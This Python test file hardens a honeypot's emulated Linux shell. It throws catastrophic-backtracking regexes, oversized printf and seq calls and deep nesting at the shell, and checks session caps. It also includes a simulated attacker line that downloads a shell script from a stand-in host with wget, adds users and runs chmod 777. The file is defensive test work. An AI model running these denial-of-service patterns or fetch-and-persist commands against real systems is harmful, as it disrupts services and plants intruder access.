"""Stage 69 hardening of the fake Linux shell: nothing a visitor types may hang the event loop, raise out of shell(), or
grow a session without bound. Patterns are hostile on purpose; the download and persistence strings the shell watches for
are not needed here."""
import re
import time
import unittest
from unittest import mock

from uninvited import linuxshell as L
from uninvited import shlang

LIMIT = 0.5
A = "a" * 190


def run(cmd, sess=None):
    s = sess or L.Session(user="root", peer="198.51.100.9", via="telnet")
    s.cwd = s.home
    t = time.perf_counter()
    r = L.shell(cmd, s)
    return r["out"], time.perf_counter() - t, s


class Fast(unittest.TestCase):
    def fast(self, cmd, sess=None):
        out, took, _s = run(cmd, sess)
        self.assertIsInstance(out, str)
        self.assertLess(took, LIMIT, f"{cmd[:80]!r} took {took:.2f}s")
        return out


REPRODUCERS = [
    f"echo {A}b | grep -E '(a|aa)+$'",
    f"echo {A}b | grep -E '(a|a)*c'",
    f"echo {A}b | grep -E '((a+))+c'",
    f"echo {A}b | grep -E '(.*a){{12}}c'",
    f"echo {'a' * 200} | grep -E 'a*a*a*a*a*a*c'",
    f"echo {A}b | sed -E 's/(a+)+c/x/'",
    f"echo {A}b | sed -n '/(a+)+c/p'",
    f"echo {A}b | awk '/(a+)+c/{{print}}'",
    "x=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaab; [[ $x =~ ^((a+))+$ ]] && echo y",
    "x=$(printf 'a%.0s' {1..60})b; echo ${x//a*a*a*a*a*a*a*a*a*a*c/z}",
    "x=$(printf 'a%.0s' {1..60})b; echo ${x/a*a*a*a*a*c/z}",
    "echo abc | sed -n '/(/p'",
    "echo abc | sed -n '/[/p'",
    "echo abc | awk '/(/{print}'",
    "seq 99999999999",
    "seq 1 99999999999999999999 7",
    "printf '%99999999999s' a",
    "printf '%0999999999d' 1",
    "printf '%*s' 99999999 a",
    "printf '%.99999999f' 1",
    "printf '%*s' -99999999 a",
    "for a in 1 2 3 4 5 6 7 8 9; do for b in 1 2 3 4 5 6 7 8 9; do for c in 1 2 3 4 5 6 7 8 9; do for d in 1 2 3; do export V$a$b$c$d=x; done; done; done; done",
    "for i in 1 2; do " * 340,
    "echo " + "$(" * 250,
]


class Reproducers(Fast):
    def test_every_reported_reproducer_returns_quickly_and_does_not_raise(self):
        for cmd in REPRODUCERS:
            with self.subTest(cmd=cmd[:70]):
                self.fast(cmd)

    def test_the_session_is_usable_afterwards(self):
        s = L.Session(user="root", peer="198.51.100.9", via="telnet")
        for cmd in REPRODUCERS[:12]:
            self.fast(cmd, s)
        self.assertEqual(self.fast("echo still here", s), "still here\n")

    def test_bad_patterns_answer_like_the_real_tools(self):
        self.assertIn("Unmatched [", self.fast("echo abc | sed -n '/[/p'"))
        self.assertIn("Unmatched ( or", self.fast("echo abc | sed -E -n '/(/p'"))
        self.assertIn("syntax error", self.fast("echo abc | awk '/(/{print}'"))
        self.assertIn("Unmatched ( or", self.fast("echo abc | grep -E '(abc'"))
        self.assertEqual(self.fast("echo 'a(b' | grep '('"), "a(b\n")        # in a basic regex a bare ( is just a (
        self.assertEqual(self.fast("echo 'a(b' | sed -n '/(/p'"), "a(b\n")

    def test_printf_and_seq_are_capped(self):
        out = self.fast("printf '%99999999999s' a")
        self.assertLessEqual(len(out), L.MAX_OUTPUT)
        self.assertEqual(self.fast("seq 99999999999").count("\n"), 200)
        self.assertLessEqual(len(shlang.printf(["%99999999s", "a"])), shlang.MAX_PRINTF_OUT)
        self.assertLessEqual(len(shlang.printf(["%.99999999f", "1"])), shlang.MAX_PRINTF_WIDTH + 8)


REGEXES = [
    "(a+)+c", "(a*)*c", "(a|aa)+$", "(a|a)*c", "((a+))+c", "(.*a){12}c", "a*a*a*a*a*a*c", "(a+)+$", "(a?){30}a{30}",
    "(x+x+)+y", "([a-z]+)*$", "(a|b|ab)*c", "^(a+)+$", r"(\w+\s?)*$", "(.*)*c", "(.+)+x", "((a*)*)*c", "(a{1,99999}){1,99999}",
    "a{1,99999}", "a{99999}", ".{1,50000}c", "(a+){2,}b", "(", ")", "[", "[a-", "a**", "+a", "a{2}{3}", r"\1", r"(a)\1",
    r"(a+)\1+", "(?=a)a", "(?!b)a+", "(?<=a)b", "(?P<n>a)(?P=n)", "(?i)a", "^(?:a+)+$", "a*b*c*d*e*f*g", ".*.*.*.*c",
    "(a|b)*(a|b)*(a|b)*c", "[a-z]*[a-z]*[a-z]*!", r"\d+\d+\d+\d+x", "(.{1,10}){1,10}c", "a?" * 60 + "a" * 60,
    "a*" * 30 + "c", "(a|aa|aaa|aaaa)+$", "((((((((((a+))))))))))+c", "(?:a*)*c", "(a+|b+)*c", "a{,}a{,}a{,}c", "x" * 400,
]


def _glob_cmds(p):
    return [
        f"S={A}b; echo $S | grep -E '{p}'",
        f"S={A}b; echo $S | grep -e '{p}'",
        f"S={A}b; echo $S | grep -P '{p}'",
        f"S={A}b; echo $S | grep -o '{p}'",
        f"S={A}b; echo $S | grep -oiw '{p}'",
        f"S={A}b; echo $S | sed -E 's/{p}/x/g'",
        f"S={A}b; echo $S | sed -n '/{p}/p'",
        f"S={A}b; echo $S | sed 's/{p}/x/'",
        f"S={A}b; echo $S | awk '/{p}/{{print}}'",
        f"S={A}b; expr $S : '{p}'",
    ]


class HostileRegexCorpus(Fast):
    def test_hostile_regexes_never_hang_or_raise(self):
        self.assertGreaterEqual(len(REGEXES), 40)
        worst = 0.0
        for p in REGEXES:
            if "'" in p or "/" in p:
                continue
            for cmd in _glob_cmds(p):
                with self.subTest(cmd=cmd[-60:]):
                    _out, took, _ = run(cmd)
                    worst = max(worst, took)
                    self.assertLess(took, LIMIT, f"{cmd[-70:]!r} took {took:.2f}s")
        self.assertLess(worst, LIMIT)

    def test_hostile_regexes_in_double_brackets_and_on_long_subjects(self):
        for p in REGEXES:
            if re.search(r"[\s'/\\]", p) or len(p) > 100:
                continue
            with self.subTest(p=p):
                self.fast(f"x={A}b; [[ $x =~ {p} ]] && echo y")
        long_ = "y=" + "$x" * 20
        for p in ("a*a*c", "(a|aa)+$", "a*b", ".*.*.*c", "[a-z]*[a-z]*[a-z]*!"):
            with self.subTest(p=p):
                for tool in (f"grep -E '{p}'", f"sed -E 's/{p}/z/'", f"awk '/{p}/'"):
                    self.fast("x=$(printf 'a%.0s' {1..100}); " + long_ + f"; echo $y | {tool}")

    def test_hostile_shell_patterns_never_hang(self):
        pats = ["a*a*a*a*a*a*a*a*c", "*a*a*a*a*a*a*a*a*a*a*c", "a?a?a?a?a?a?a?a?a?a?c", "[a-z]*[a-z]*[a-z]*[a-z]*[a-z]*c",
                "a*a*a*a*a*c", "*" * 50 + "c", "?*" * 40 + "c", "a[", "[!a", "[]a*a*a*a*a*c"]
        for p in pats:
            q = p.replace("'", "")
            for cmd in (f"x={A}{A}b; echo ${{x//{q}/z}}", f"x={A}{A}b; echo ${{x/{q}/z}}", f"x={A}{A}b; echo ${{x#{q}}}",
                        f"x={A}{A}b; echo ${{x##{q}}}", f"x={A}{A}b; echo ${{x%{q}}}", f"x={A}{A}b; echo ${{x%%{q}}}",
                        f"x={A}{A}b; case $x in {q}) echo y;; *) echo n;; esac", f"x={A}{A}b; [[ $x == {q} ]] && echo y",
                        f"find / -name '{q}'", f"ls /etc/{q}"):
                with self.subTest(cmd=cmd[-60:]):
                    self.fast(cmd)


class StillWorks(Fast):
    TABLE = [
        ("printf 'root:x:0\\nadmin:x:1\\nbob:x:2\\n' | grep -E 'root|admin'", "root:x:0\nadmin:x:1\n"),
        ("printf 'root:x:0\\nadmin:x:1\\n' | grep -e root -e admin", "root:x:0\nadmin:x:1\n"),
        ("printf '#c\\nreal\\n' | grep -v '^#'", "real\n"),
        ("echo hello | grep -c ell", "1\n"),
        ("echo ROOT | grep -i root", "ROOT\n"),
        ("echo 'a root b' | grep -ow root", "root\n"),
        ("echo abc123 | grep -oE '[0-9]+'", "123\n"),
        ("echo abc123 | grep -E '[0-9]{3}'", "abc123\n"),
        ("echo 'root:x:0:0:root:/root:/bin/bash' | grep -E '^root.*bash$'", "root:x:0:0:root:/root:/bin/bash\n"),
        ("echo 10.0 | grep -E '^[0-9]+\\.[0-9]+$'", "10.0\n"),
        ("echo 'a.b' | grep -F 'a.b'", "a.b\n"),
        ("echo 'a|b' | grep 'a\\|x'", "a|b\n"),
        ("echo foo | sed 's/foo/bar/'", "bar\n"),
        ("echo hello | sed 's/l/L/g'", "heLLo\n"),
        ("echo 12-5 | sed -E 's/([0-9]+)-([0-9]+)/\\2-\\1/'", "5-12\n"),
        ("echo ab | sed 's/\\(a\\)b/\\1X/'", "aX\n"),
        ("echo ab | sed 's/a/[&]/'", "[a]b\n"),
        ("printf 'a\\nb\\n' | sed -n '/b/p'", "b\n"),
        ("printf 'a\\nb\\n' | sed '/a/d'", "b\n"),
        ("printf 'a\\nb\\n' | sed -n '2p'", "b\n"),
        ("echo 'a b c' | awk '{print $1}'", "a\n"),
        ("printf 'root x\\nbob y\\n' | awk '/root/{print $2}'", "x\n"),
        ("echo 'a:b' | awk -F: '{print $2}'", "b\n"),
        ("x=123; [[ $x =~ ^[0-9]+$ ]] && echo num", "num\n"),
        ("x=12a; [[ $x =~ ^[0-9]+$ ]] || echo not", "not\n"),
        ("x=banana; echo ${x//a/b}", "bbnbnb\n"),
        ("x=banana; echo ${x/a/_}", "b_nana\n"),
        ("x=banana; echo ${x//a?/_}", "b__a\n"),
        ("x=banana; echo ${x/b*n/Z}", "Za\n"),
        ("x=file.txt; echo ${x%.txt}", "file\n"),
        ("x=a.b.c; echo ${x%%.*}", "a\n"),
        ("x=/a/b/c; echo ${x##*/}", "c\n"),
        ("x=/a/b/c; echo ${x#*/}", "a/b/c\n"),
        ("x=hello.txt; case $x in *.txt) echo txt;; *) echo other;; esac", "txt\n"),
        ("x=hello; case $x in h?llo) echo y;; esac", "y\n"),
        ("x=abc; [[ $x == a* ]] && echo y", "y\n"),
        ("x=abc; [[ $x == b* ]] || echo n", "n\n"),
        ("expr hello : hel", "3\n"),
        ("expr abc : 'a.*'", "3\n"),
        ("find /etc -name 'passw*'", "/etc/passwd\n"),
        ("printf '%5s|' ab", "   ab|"),
        ("printf '%03d\\n' 7", "007\n"),
        ("printf '%-4s|' a", "a   |"),
        ("printf '%*d' 5 3", "    3"),
        ("printf '%.2f\\n' 3.14159", "3.14\n"),
        ("seq 3", "1\n2\n3\n"),
        ("seq 2 4", "2\n3\n4\n"),
        ("echo aaa | tr -s a", "a\n"),
    ]

    def test_normal_attacker_patterns_still_do_what_they_did(self):
        for cmd, want in self.TABLE:
            with self.subTest(cmd=cmd):
                out = self.fast(cmd)
                if cmd.startswith("find"):
                    self.assertIn(want, out)
                else:
                    self.assertEqual(out, want)

    def test_the_helper_rules(self):
        safe = ["root|admin", "^#", "foo", "[0-9]+", "^root.*bash$", "colou?r", "(ab)+", "(a|b)?c", r"^\s*#", "x{2,5}", r"\.conf$", "(?:ab)c"]
        risky = ["(a+)+", "(a|b)*", "(.*a){3}",r"(a)\1", "(?=a)a", "(?<!a)b", "a*b*c*", "x" * 121, "a{1,5000}", "(a+)+?",
                 "((a))+" + "b*" + "c*" + "d*", "a?" * 9]
        for p in safe:
            with self.subTest(p=p):
                self.assertFalse(shlang.safe_regex(p).literal)
        for p in risky:
            with self.subTest(p=p):
                self.assertTrue(shlang.safe_regex(p).literal)
        with self.assertRaises(re.error):
            shlang.safe_regex("a(")
        self.assertEqual(shlang.safe_regex("(a+)+c").search("x(a+)+c").group(0), "(a+)+c")
        self.assertEqual(len(shlang.safe_regex("a+").sub("", "a" * 3000)), 1000)          # only the first 2000 characters are read
        self.assertIsNone(shlang.safe_regex("a*a*c").search("a" * 300 + "c"[:0]))
        self.assertTrue(shlang.safe_fnmatch("a" * 30 + "c", "a*a*a*a*a*a*a*c") is False)
        self.assertTrue(shlang.safe_fnmatch("abc", "a*c"))
        self.assertEqual(shlang.regex_error_text(re.error("missing ), unterminated subpattern")), "Unmatched ( or \\(")


class BenignLinearPatterns(Fast):
    """Shapes whose backtracking stays linear are real regexes, not text, so a decoy does not give itself away."""
    CASES = [
        (r"^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$", ["10.20.4.12", "1.2.3.4"], ["10.20.4", "a.b.c.d", "1.2.3.4.5"]),
        (r"[0-9]{1,3}(\.[0-9]{1,3}){3}", ["ip 10.20.4.12 up", "1.2.3.4"], ["10.20.4", "x.y.z.w"]),
        (r"^[a-z]+@[a-z]+\.[a-z]+$", ["bob@evil.com"], ["bob@evil", "BOB@evil.com", "bob evil.com"]),
        (r"inet [0-9.]+", ["    inet 10.20.4.12/24"], ["inet6 ::1", "net 1.2"]),
        (r"^[A-Za-z0-9_]+:[^:]*:[0-9]+:[0-9]+:", ["root:x:0:0:root"], ["root:x:a:0:"]),
    ]

    def test_they_are_matched_as_real_regexes(self):
        for p, yes, no in self.CASES:
            with self.subTest(p=p):
                self.assertFalse(shlang.safe_regex(p).literal)
                for line in yes:
                    out, took, _ = run(f"echo '{line}' | grep -E '{p}'")
                    self.assertTrue(out.strip(), f"{p} should match {line!r}")
                    self.assertLess(took, 0.1)
                for line in no:
                    out, took, _ = run(f"echo '{line}' | grep -E '{p}'")
                    self.assertEqual(out, "", f"{p} should not match {line!r}")
                    self.assertLess(took, 0.1)

    def test_the_rule_still_rejects_the_dangerous_shapes(self):
        for p in ("a*a*a*c", r"\d+\d+\d+x", "[a-z]+[a-z]+[a-z]+!", ".*a.*b.*c", "[0-9]+.[0-9]+.[0-9]+", "(.*a){12}c", "(a+)+c",
                  "([0-9]+\\.){3}", "(\\.[0-9]{1,3}){9}", "(\\.[0-9]{1,3})+", "[0-9]+x?[0-9]+y?[0-9]+",
                  "[0-9]+0[0-9]+0[0-9]+0", "a+,a+,a+,a+,a+,a+,a+,"):
            with self.subTest(p=p):
                self.assertTrue(shlang.safe_regex(p).literal)
        self.assertFalse(shlang.safe_regex("a+,a+,a+,a+,a+,a+").literal)
        self.assertEqual(shlang._compiled(r"^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$", 0).cap, 200)


class Bounds(Fast):
    def test_variables_are_capped(self):
        _out, _took, s = run("for a in 1 2 3 4 5 6 7 8 9; do for b in 1 2 3 4 5 6 7 8 9; do for c in 1 2 3 4 5 6 7 8 9; do export V$a$b$c=x; done; done; done")
        self.assertLessEqual(len(s.env), L.MAX_ENV)
        self.assertEqual(len(s.env), L.MAX_ENV)
        self.assertEqual(self.fast("V111=y; echo $V111", s), "y\n")                       # an existing name can still be changed
        s.env["k"] = "x" * 10000
        self.assertEqual(len(s.env.get("k", "")), 0 if "k" not in s.env else L.MAX_ENV_VALUE)

    def test_every_assignment_path_obeys_the_cap(self):
        for body in ("export {n}=1", "{n}=1", "declare {n}=1", "local {n}=1", "let {n}=1", "for {n} in 1; do :; done", "printf -v {n} %s 1",
                     "echo ${{{n}:=1}}", "(( {n} = 1 ))"):
            s = L.Session(user="root", peer="198.51.100.9", via="telnet")
            for i in range(240):
                L.shell(body.format(n=f"v{i}"), s)
            with self.subTest(body=body):
                self.assertLessEqual(len(s.env), L.MAX_ENV)

    def test_env_value_cap_and_arrays(self):
        e = L._Env()
        e["k"] = "x" * 10000
        self.assertEqual(len(e["k"]), L.MAX_ENV_VALUE)
        s = L.Session(user="root", peer="198.51.100.9", via="telnet")
        L.shell("v=$(printf 'x%.0s' {1..100}); declare -A m; for i in {1..25}; do for j in {1..25}; do m[$i-$j]=$v; done; done", s)
        m = s.arrays["m"]
        self.assertLess(len(m), shlang.MAX_ARRAY)
        self.assertLessEqual(sum(len(str(k)) + len(str(x)) for k, x in m.items()), L.MAX_ARRAY_BYTES)
        for i in range(40):
            L.shell(f"arr{i}=(1 2 3)", s)
        self.assertLessEqual(len(s.arrays), L.MAX_ARRAYS)

    def test_other_session_tables_are_capped(self):
        s = L.Session(user="root", peer="198.51.100.9", via="telnet")
        for i in range(80):
            L.shell(f"wget -q http://203.0.113.{i % 250}/f{i}.sh -O /tmp/f{i}; useradd u{i}; groupadd g{i}; chmod 777 /tmp/f{i}", s)
            L.shell(f"f{i}() {{ echo {i}; }}", s)
        self.assertLessEqual(len(s.fetched), L.MAX_FETCHED)
        self.assertLessEqual(len(s.downloads), L.MAX_FETCHED)
        self.assertLessEqual(len(s.files), L.MAX_FILES)
        self.assertLessEqual(len(s.users), L.MAX_USERS)
        self.assertLessEqual(len(s.funcs), 10)
        self.assertLessEqual(len(s.groups), 30)
        self.assertLessEqual(len(s.modes), L.MAX_MODES)
        self.assertLessEqual(len(s.persist), L.MAX_PERSIST)
        self.assertLessEqual(len(s.units), 30)


class TimeBudget(Fast):
    def test_an_input_that_runs_out_of_time_stops_and_keeps_its_output(self):
        s = L.Session(user="root", peer="198.51.100.9", via="telnet")
        with mock.patch.object(L, "TIME_BUDGET", 0.05):
            out, took, _ = run("for i in {1..25}; do for j in {1..25}; do for k in {1..25}; do x=$(echo $i$j$k | sed 's/1/2/'); done; done; done; echo done", s)
        self.assertLess(took, LIMIT)
        self.assertNotIn("done", out)
        self.assertEqual(self.fast("echo again", s), "again\n")                              # the next input has its own budget
        self.assertEqual(s.deadline, 0.0)

    def test_output_so_far_is_returned(self):
        with mock.patch.object(L, "TIME_BUDGET", -1.0):
            out = self.fast("echo a; echo b")
        self.assertEqual(out, "")
        self.assertEqual(self.fast("echo a; echo b"), "a\nb\n")

    def test_run_line_without_a_deadline_is_unlimited(self):
        s = L.Session()
        self.assertEqual(L.run_line("echo a; echo b", s), "a\nb\n")


class NeverRaises(Fast):
    def test_a_command_that_raises_ends_only_that_command(self):
        def boom(args, sess, piped):
            raise MemoryError("x")
        with mock.patch.dict(L.TABLE, {"boom": boom}):
            out = self.fast("boom; echo after")
        self.assertIn("after", out)
        self.assertNotIn("Traceback", out)

    def test_a_failure_anywhere_returns_a_plain_error(self):
        s = L.Session(user="root", peer="198.51.100.9", via="telnet")
        with mock.patch.object(L, "run_line", side_effect=RecursionError("deep")):
            r = L.shell("echo hi", s)
        self.assertEqual(r["out"], L.FAIL_TEXT)
        self.assertEqual(r["fetch"], [])
        self.assertEqual(self.fast("echo ok", s), "ok\n")
        with mock.patch.object(L, "_shell", side_effect=ValueError("x")):
            self.assertEqual(L.shell("echo hi", s)["out"], L.FAIL_TEXT)

    def test_base_exceptions_still_propagate(self):
        def stop(args, sess, piped):
            raise KeyboardInterrupt()
        with mock.patch.dict(L.TABLE, {"stopme": stop}), self.assertRaises(KeyboardInterrupt):
            run("stopme")

    def test_sources_stay_clean(self):
        for mod in (L, shlang):
            with open(mod.__file__, encoding="utf-8") as fh:
                src = fh.read()
            for banned in ("import socket", "import subprocess", "import os", "os.system", "eval(", "exec(", "open("):
                self.assertNotIn(banned, src)


if __name__ == "__main__":
    unittest.main()
